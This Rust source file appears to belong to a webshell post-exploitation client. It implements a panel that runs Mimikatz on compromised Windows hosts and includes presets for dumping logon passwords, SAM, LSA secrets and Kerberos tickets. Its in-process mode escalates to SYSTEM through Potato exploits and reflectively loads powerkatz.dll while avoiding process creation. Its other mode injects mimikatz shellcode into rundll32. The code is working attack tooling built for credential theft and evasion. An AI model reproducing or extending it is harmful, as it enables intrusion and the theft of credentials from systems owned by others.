//! Auto-split tool panel from the monolithic post_ex module.

use super::potato::PotatoState;
use super::*;

const MIMIKATZ_ARGS_PRESETS: &[(&str, &str)] = &[
    (
        "logonpasswords",
        "\"privilege::debug\" \"sekurlsa::logonpasswords\" \"exit\"",
    ),
    (
        "wdigest",
        "\"privilege::debug\" \"sekurlsa::wdigest\" \"exit\"",
    ),
    ("msv", "\"privilege::debug\" \"sekurlsa::msv\" \"exit\""),
    (
        "tickets",
        "\"privilege::debug\" \"sekurlsa::tickets\" \"exit\"",
    ),
    ("sam", "\"privilege::debug\" \"lsadump::sam\" \"exit\""),
    (
        "secrets",
        "\"privilege::debug\" \"lsadump::secrets\" \"exit\"",
    ),
    (
        "lsa /patch",
        "\"privilege::debug\" \"lsadump::lsa /patch\" \"exit\"",
    ),
];

struct MimikatzState {
    mode: String,
    args: String,
    read_wait_ms: u32,
    spawn_to: String,
    terminate: bool,
    output: String,
    console: String,
    show_raw: bool,
    last_task_id: Option<String>,
    last_elapsed_ms: Option<u64>,
    last_meta: Option<String>,
    error: Option<String>,
    started_at: Option<Instant>,
    pending: Option<PendingResult<Value>>,
}

impl Default for MimikatzState {
    fn default() -> Self {
        Self {
            mode: "inproc".to_string(),
            args: "\"privilege::debug\" \"sekurlsa::logonpasswords\" \"exit\"".to_string(),
            read_wait_ms: 30000,
            spawn_to: DEFAULT_SHELLCODE_SPAWN_FILE.to_string(),
            terminate: true,
            output: String::new(),
            console: String::new(),
            show_raw: false,
            last_task_id: None,
            last_elapsed_ms: None,
            last_meta: None,
            error: None,
            started_at: None,
            pending: None,
        }
    }
}

pub fn render_mimikatz(ui: &mut Ui, shell_id: &str, state: &mut DesktopAppState) {
    let palette = state.palette();
    let backend = state.backend.clone();
    let _ = take_tab_refresh(state, shell_id, WorkbenchTab::Mimikatz);
    // In-process Potato→SYSTEM→powerkatz reflection needs the .NET `mimikatz`
    // runtime module (C# / .NET Core). Java targets use shellcode spawn instead.
    let runtime_lower = state
        .find_shell(shell_id)
        .map(|s| format!("{:?}", s.runtime).to_ascii_lowercase())
        .unwrap_or_default();
    let supports_inproc = ws_family::family_for_runtime(&runtime_lower)
        .is_some_and(|f| f.supports_module("mimikatz"));

    let mut run_now = false;
    let mut do_cancel = false;
    let mut toast_err: Option<String> = None;
    let mut online_ms: Option<u64> = None;
    let mut mark_online = false;

    {
        let st = state
            .workbench_store
            .get_or_default::<MimikatzState>(shell_id);
        if !supports_inproc && st.mode == "inproc" {
            st.mode = "direct".to_string();
        }
        if let Some(res) = PendingResult::poll_slot(&mut st.pending) {
            let ms = st
                .started_at
                .take()
                .map(|t| (t.elapsed().as_millis() as u64).max(1));
            st.last_elapsed_ms = ms;
            match res {
                Ok(v) => {
                    mark_online = true;
                    if ms.is_some() {
                        online_ms = ms;
                    }
                    st.error = None;
                    st.last_task_id = extract_task_id(&v);
                    st.output = pretty_json(&v);
                    st.console = format_console_result("mimikatz", &v);
                    st.show_raw = false;
                }
                Err(e) => {
                    let msg = format!("Mimikatz 执行失败: {e}");
                    st.error = Some(msg.clone());
                    toast_err = Some(msg);
                }
            }
        }
    }
    if mark_online {
        state.mark_shell_online(shell_id, None, online_ms);
    }
    if let Some(err) = toast_err {
        state.toast_error(err.clone());
        state.push_log(LogLevel::Error, format!("[{shell_id}] {err}"));
    }

    let (loading_now, can_run_now) = {
        let st = state
            .workbench_store
            .get_or_default::<MimikatzState>(shell_id);
        (st.pending.is_some(), !st.args.trim().is_empty())
    };
    if !loading_now
        && can_run_now
        && ui.input_mut(|i| i.consume_key(Modifiers::COMMAND, Key::Enter))
    {
        run_now = true;
    }

    let ctx_active = state
        .workbench_store
        .get::<PotatoState>(shell_id)
        .map(|p| p.ctx_active)
        .unwrap_or(false);

    workbench_toolbar(ui, &palette, |ui| {
        let st = state
            .workbench_store
            .get_or_default::<MimikatzState>(shell_id);
        let loading = st.pending.is_some();
        let can_run = !st.args.trim().is_empty();
        ui.horizontal(|ui| {
            ui.label(
                RichText::new("mimikatz · 内存凭据导出")
                    .monospace()
                    .size(metrics::FONT_SM)
                    .color(palette.text_primary),
            );
            status_badge(ui, &palette, "mimikatz-64", BadgeTone::Info);
            if ctx_active && st.mode == "inproc" {
                status_badge(
                    ui,
                    &palette,
                    "全局 SYSTEM 上下文已启用 · 跳过 Potato",
                    BadgeTone::Success,
                );
            }
            ui.with_layout(Layout::right_to_left(Align::Center), |ui| {
                let resp = ui
                    .add_enabled_ui(can_run && !loading, |ui| {
                        primary_button(ui, &palette, "执行 (Run)")
                    })
                    .inner
                    .on_hover_text("内存加载 mimikatz 并执行 (Ctrl+Enter)")
                    .on_disabled_hover_text("请填写 mimikatz 参数");
                if resp.clicked() {
                    run_now = true;
                }
                if loading {
                    if secondary_button(ui, &palette, "取消").clicked() {
                        do_cancel = true;
                    }
                    ui.spinner();
                }
            });
        });
    });

    if do_cancel {
        let st = state
            .workbench_store
            .get_or_default::<MimikatzState>(shell_id);
        st.pending = None;
        st.started_at = None;
        state.toast_info("已取消等待当前 Mimikatz 请求");
    }

    ui.spacing_mut().item_spacing = Vec2::ZERO;
    {
        let st = state
            .workbench_store
            .get_or_default::<MimikatzState>(shell_id);
        plugin_form_strip(ui, &palette, |ui| {
            ui.horizontal_wrapped(|ui| {
                form_label(ui, &palette, "执行方式:");
                if supports_inproc
                    && ghost_button(
                        ui,
                        &palette,
                        "进程内提权 (Potato → SYSTEM → powerkatz)",
                        st.mode == "inproc",
                    )
                    .clicked()
                {
                    st.mode = "inproc".to_string();
                }
                if ghost_button(
                    ui,
                    &palette,
                    if supports_inproc {
                        "直接加载 mimikatz-64.exe"
                    } else {
                        "Shellcode 注入 mimikatz-64.exe (.NET/Java 通用)"
                    },
                    st.mode == "direct",
                )
                .clicked()
                {
                    st.mode = "direct".to_string();
                }
            });
            ui.horizontal_wrapped(|ui| {
                form_label(ui, &palette, "参数:");
                form_input(
                    ui,
                    &mut st.args,
                    520.0,
                    "\"privilege::debug\" \"sekurlsa::logonpasswords\" \"exit\"",
                );
                form_label(ui, &palette, "等待(ms):");
                ui.add(
                    egui::DragValue::new(&mut st.read_wait_ms)
                        .range(1000..=MAX_SHELLCODE_WAIT_MS)
                        .suffix(" ms"),
                );
            });
            ui.horizontal_wrapped(|ui| {
                form_label(ui, &palette, "快捷命令:");
                for (label, value) in MIMIKATZ_ARGS_PRESETS {
                    if ghost_button(ui, &palette, label, st.args.trim() == *value).clicked() {
                        st.args = (*value).to_string();
                    }
                }
            });
            if st.mode == "inproc" {
                ui.horizontal_wrapped(|ui| {
                    form_label(ui, &palette, "宿主进程:");
                    form_input(ui, &mut st.spawn_to, 300.0, DEFAULT_SHELLCODE_SPAWN_FILE);
                    ui.checkbox(&mut st.terminate, "执行后终止宿主");
                });
                ui.label(
                    RichText::new(
                        "说明 (进程内反射): 目标端后台线程执行：若“土豆提权”页已启用全局 SYSTEM 上下文，宿主进程直接以 SYSTEM 启动并跳过 Potato；否则依次用 PrintNotify/SweetPotato/GodPotato/EFSRPC 取 SYSTEM 令牌 → SetThreadToken → 反射映射 powerkatz.dll 执行 mimikatz，零 CreateProcess。需要目标进程具备 SeImpersonatePrivilege（IIS AppPool / 服务账户常见）；返回结果需要等待任务结束（较慢时把等待毫秒调到 40000~60000）。",
                    )
                    .size(metrics::FONT_XS)
                    .color(palette.text_muted),
                );
            } else {
                ui.horizontal_wrapped(|ui| {
                    form_label(ui, &palette, "宿主进程:");
                    form_input(ui, &mut st.spawn_to, 300.0, DEFAULT_SHELLCODE_SPAWN_FILE);
                    ui.checkbox(&mut st.terminate, "执行后终止宿主");
                });
                ui.label(
                    RichText::new(
                        "说明: 将内置 mimikatz-64.exe 转为内存 shellcode 注入宿主进程（默认 rundll32.exe）执行，参数附加在宿主进程命令行后；输出经管道回传。需要 Windows x64 目标与 SeDebugPrivilege（管理员/SYSTEM）；普通权限会话会回显 privilege::debug 失败。",
                    )
                    .size(metrics::FONT_XS)
                    .color(palette.text_muted),
                );
            }
        });
    }

    Frame::NONE
        .inner_margin(Margin::symmetric(10, 8))
        .show(ui, |ui| {
            let console_h = ui.available_height().max(240.0);
            let (loading, tid, elapsed, meta, mut console, mut raw, mut show_raw, mut err) = {
                let st = state
                    .workbench_store
                    .get_or_default::<MimikatzState>(shell_id);
                (
                    st.pending.is_some(),
                    st.last_task_id.clone(),
                    st.last_elapsed_ms,
                    st.last_meta.clone(),
                    std::mem::take(&mut st.console),
                    std::mem::take(&mut st.output),
                    st.show_raw,
                    st.error.take(),
                )
            };
            render_console_pane(
                ui,
                &palette,
                state,
                &format!("mimi_out_{shell_id}"),
                loading,
                tid.as_deref(),
                elapsed,
                meta.as_deref(),
                console_h,
                &mut console,
                &mut raw,
                &mut show_raw,
                &mut err,
            );
            let st = state
                .workbench_store
                .get_or_default::<MimikatzState>(shell_id);
            st.console = console;
            st.output = raw;
            st.show_raw = show_raw;
            st.error = err;
        });

    if run_now {
        let st = state
            .workbench_store
            .get_or_default::<MimikatzState>(shell_id);
        if st.pending.is_none() {
            let args_text = st.args.trim().to_string();
            if args_text.is_empty() {
                st.error = Some("请填写 mimikatz 参数".to_string());
            } else {
                let inproc = supports_inproc && st.mode == "inproc";
                if inproc {
                    st.error = None;
                    st.last_meta = Some("mimikatz · 进程内提权".to_string());
                    st.started_at = Some(Instant::now());
                    st.pending = Some(backend.invoke_module(
                        shell_id,
                        "mimikatz",
                        build_module_params(
                            "run",
                            json!({
                                "mimikatzBase64": base64::engine::general_purpose::STANDARD
                                    .encode(WS_MIMIKATZ_BYTES),
                                "command": args_text,
                                "channel": "auto",
                                "lsaFallback": "true",
                                "readWaitTime": st.read_wait_ms.min(MAX_SHELLCODE_WAIT_MS),
                            }),
                        ),
                    ));
                    return;
                }
                let args = if inproc {
                    json!({})
                } else {
                    let exe_line = format!("{} {}", st.spawn_to.trim(), args_text);
                    json!({
                        "peBase64": base64::engine::general_purpose::STANDARD
                            .encode(MIMIKATZ64_BYTES),
                        "type": "spawn",
                        "excuteFile": exe_line,
                        "readWaitTime": st.read_wait_ms.min(MAX_SHELLCODE_WAIT_MS),
                        "terminate": st.terminate,
                    })
                };
                st.error = None;
                st.last_meta = Some(
                    if inproc {
                        "mimikatz · 进程内提权"
                    } else {
                        "mimikatz · 直接加载"
                    }
                    .to_string(),
                );
                st.started_at = Some(Instant::now());
                st.pending = Some(backend.invoke_module(
                    shell_id,
                    "shellcode",
                    build_module_params("run", args),
                ));
            }
        }
    }
}

// ---------------------------------------------------------------------------
// 7. NetReconTab: Godzilla 同款“内网信息获取”（Pillager / hunter 两个内置载荷）
// ---------------------------------------------------------------------------
